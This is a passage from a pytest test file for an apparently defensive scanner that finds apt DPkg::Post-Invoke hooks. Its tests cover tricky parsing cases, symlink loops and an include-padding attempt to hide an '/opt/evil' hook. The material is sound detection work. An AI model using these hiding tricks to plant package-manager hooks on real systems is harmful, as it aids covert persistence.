            ["/opt/rooted-main"],
            id="above_an_absolute_main_file",
        ),
        pytest.param(
            'RootDir "/opt/root"; #clear RootDir;', ["/opt/default"], id="cleared"
        ),
        pytest.param('RootDir "";', ["/opt/default"], id="empty"),
    ],
)
def test_main_file_is_read_below_the_root_folder_the_parts_set(
    tmp_path: Path, settings: str, commands: list[str]
) -> None:
    """apt puts RootDir in front of the path of its main file."""
    files = {
        "etc/apt/apt.conf": _post_invoke("/opt/default"),
        "opt/root/etc/apt/apt.conf": _post_invoke("/opt/rooted"),
        "opt/root/m.conf": _post_invoke("/opt/rooted-main"),
    }

    assert _commands(_drop_in_context(tmp_path, settings + "\n", files)) == commands


def test_tab_in_the_name_of_the_main_file_is_read_as_eight_spaces(
    tmp_path: Path,
) -> None:
    """apt reads the main file whose name holds eight spaces for each tab written."""
    config = 'Dir::Etc::main "/opt/m\tx.conf";\n'
    files = {"opt/m        x.conf": _post_invoke("/opt/main")}

    assert _commands(_drop_in_context(tmp_path, config, files)) == ["/opt/main"]


@pytest.mark.parametrize(
    ("written", "stored"),
    [
        pytest.param('"/opt/a\tb.conf"', "opt/a        b.conf", id="tab"),
        pytest.param('"/opt/%c3"%a9".conf"', "opt/é.conf", id="split_escape"),
    ],
)
def test_include_names_the_file_apt_spells(
    tmp_path: Path, written: str, stored: str
) -> None:
    """apt widens a tab to eight spaces and joins escape bytes across quote marks."""
    config = f"#include {written};\n" + _OWN
    files = {**_PROGRAMS_HELD, stored: _INNER}

    assert _commands(_drop_in_context(tmp_path, config, files)) == [
        "/opt/own",
        "/opt/inner",
    ]
    assert ledger.failures() == ()


def test_include_joins_a_raw_byte_with_the_escape_behind_it(tmp_path: Path) -> None:
    """apt joins a raw byte of an include path with the bytes of an escape after it."""
    config = b"#include /opt/\xc3%a9.conf;\n" + _OWN.encode()
    files = {**_PROGRAMS_HELD, "opt/é.conf": _INNER}

    assert _commands(_bytes_context(tmp_path, config, files)) == [
        "/opt/own",
        "/opt/inner",
    ]
    assert ledger.failures() == ()


def test_command_joins_a_raw_byte_with_the_escape_behind_it(tmp_path: Path) -> None:
    """apt joins a raw byte of an unquoted command with the bytes of an escape."""
    config = b"DPkg::Post-Invoke::q x\xc3%a9y;\n"

    assert _byte_rows(tmp_path, config) == [("DPkg::Post-Invoke::q", "xéy")]


def test_main_file_named_with_an_undecodable_byte_refuses_nothing(
    tmp_path: Path,
) -> None:
    """A main file whose name may spell a byte outside UTF-8 refuses nothing."""
    config = b'Dir::Etc::main "/opt/a\xff.conf";\n' + _OWN.encode()
    files = {f"opt/{_STORED_BYTE_SPELLING}": "[bad;\n"}
    context = _bytes_context(tmp_path, config, files)

    assert _commands(context) == ["/opt/own"]
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    ("held", "commands"),
    [
        pytest.param({}, ["/opt/own"], id="name_the_tree_lacks"),
        pytest.param(
            {f"opt/{_STORED_BYTE_SPELLING}": _INNER},
            ["/opt/own", "/opt/inner"],
            id="name_the_tree_holds",
        ),
        pytest.param(
            {f"opt/{_STORED_BYTE_SPELLING}": "[bad;\n"},
            ["/opt/own"],
            id="name_of_a_file_apt_rejects",
        ),
    ],
)
def test_include_path_that_may_spell_an_undecodable_byte_refuses_nothing(
    tmp_path: Path, held: dict[str, str], commands: list[str]
) -> None:
    """A path with a byte outside UTF-8 adds what the tree shows and refuses nothing."""
    config = b'#include "/opt/a\xff.conf";\n' + _OWN.encode()
    context = _bytes_context(tmp_path, config, {**_PROGRAMS_HELD, **held})

    assert _commands(context) == commands
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    ("line", "commands"),
    [
        pytest.param('#include "/opt/a.conf/.";', [], id="dot_behind_a_file"),
        pytest.param('#include "/opt/f/../a.conf";', [], id="parent_behind_a_file"),
        pytest.param(
            '#include "/opt//./a.conf";',
            ["/opt/own", "/opt/inner"],
            id="dot_behind_a_folder",
        ),
        pytest.param(
            '#include "/opt/d/../a.conf";',
            ["/opt/own", "/opt/inner"],
            id="parent_behind_a_folder",
        ),
    ],
)
def test_dot_parts_are_walked_behind_a_folder_and_refused_behind_a_file(
    tmp_path: Path, line: str, commands: list[str]
) -> None:
    """The kernel takes "." and ".." inside a directory, and refuses them in a file."""
    files = {"opt/a.conf": _INNER, "opt/f": "", "opt/d/keep": ""}
    context = _drop_in_context(tmp_path, line + "\n" + _OWN, files)

    assert _commands(context) == commands
    assert _refusals() == ([] if commands else [_DROP_IN])


@pytest.mark.parametrize(
    ("line", "commands"),
    [
        pytest.param('#include "/opt/null";', ["/opt/own"], id="read_as_a_file"),
        pytest.param('#include "/opt/null/";', [], id="listed_as_a_folder"),
    ],
)
def test_device_adds_nothing_as_a_file_and_refuses_as_a_folder(
    tmp_path: Path, line: str, commands: list[str]
) -> None:
    """apt reads nothing the scan sees from a device, and lists no folder there."""
    files = {_DROP_IN_FILE: line + "\n" + _OWN, "opt/keep": ""}
    context = _device_context(tmp_path, files, "/opt/null")

    assert _commands(context) == commands
    assert _refusals() == ([] if commands else [_DROP_IN])


def test_link_that_runs_through_itself_is_cut_short_and_recorded(
    tmp_path: Path,
) -> None:
    """A lookup walks a bounded number of parts, so a link into itself ends it soon."""
    config = '#include "/etc/apt/l";\n' + _OWN
    context = linked_context(
        tmp_path,
        {_DROP_IN_FILE: config},
        {"/etc/apt/l": "/etc/apt/" + "l/" * 2040 + "x"},
    )

    assert _commands(context) == ["/opt/own"]
    (failure,) = ledger.failures()
    assert (failure.artifact, failure.error) == (
        _DROP_IN,
        package_hooks._BEYOND_LOOKUP_PARTS,
    )


def test_link_in_an_included_folder_is_read_where_it_leads_to_a_file(
    tmp_path: Path,
) -> None:
    """apt reads a link of a folder that leads to a file, and passes the others over."""
    files = {
        _DROP_IN_FILE: '#include "/opt/conf.d/";\n',
        "opt/conf.d/keep": "",
        "opt/real/hook.conf": _post_invoke("/opt/linked"),
    }
    links = {
        "/opt/conf.d/10file": "../real/hook.conf",
        "/opt/conf.d/20folder": "/opt/real",
        "/opt/conf.d/30self": "/opt/conf.d/30self",
    }
    context = linked_context(tmp_path, files, links)

    findings = AptHook(context).run()

    assert [(f.path, f.value) for f in findings] == [
        ("/opt/conf.d/10file [DPkg::Post-Invoke]", "/opt/linked")
    ]
    (failure,) = ledger.failures()
    assert (failure.artifact, failure.error) == (
        _DROP_IN,
        package_hooks._BEYOND_LOOKUP_PARTS,
    )


def test_spellings_of_one_file_leave_the_parts_for_a_later_include(
    tmp_path: Path,
) -> None:
    """Short spellings of one file cost little of the parts one host looks up."""
    folders = range(_PADDING_FOLDERS)
    padding = "".join(f'#include "/etc/apt/d{n}/../empty.conf";\n' for n in folders)
    files = {
        "etc/apt/apt.conf.d/00pad": padding,
        "etc/apt/apt.conf.d/99real": '#include "/opt/evil.conf";\n',
        "etc/apt/empty.conf": "",
        **{f"etc/apt/d{n}/keep": "" for n in folders},
        "opt/evil.conf": _post_invoke("/opt/evil"),
    }
    context = linux_context(tmp_path, files)

    assert _commands(context) == ["/opt/evil"]
    assert ledger.failures() == ()


def test_rows_of_one_option_share_the_text_of_their_path(tmp_path: Path) -> None:
    """The path of the rows of one option and file is built once and shared."""
    config = 'DPkg::Post-Invoke { "/opt/a"; "/opt/b"; "/opt/c"; };\n'

    findings = AptHook(_drop_in_context(tmp_path, config)).run()

    assert len(findings) == 3
    assert len({id(finding.path) for finding in findings}) == 1
    assert len({id(finding.time_evidence) for finding in findings}) == 1
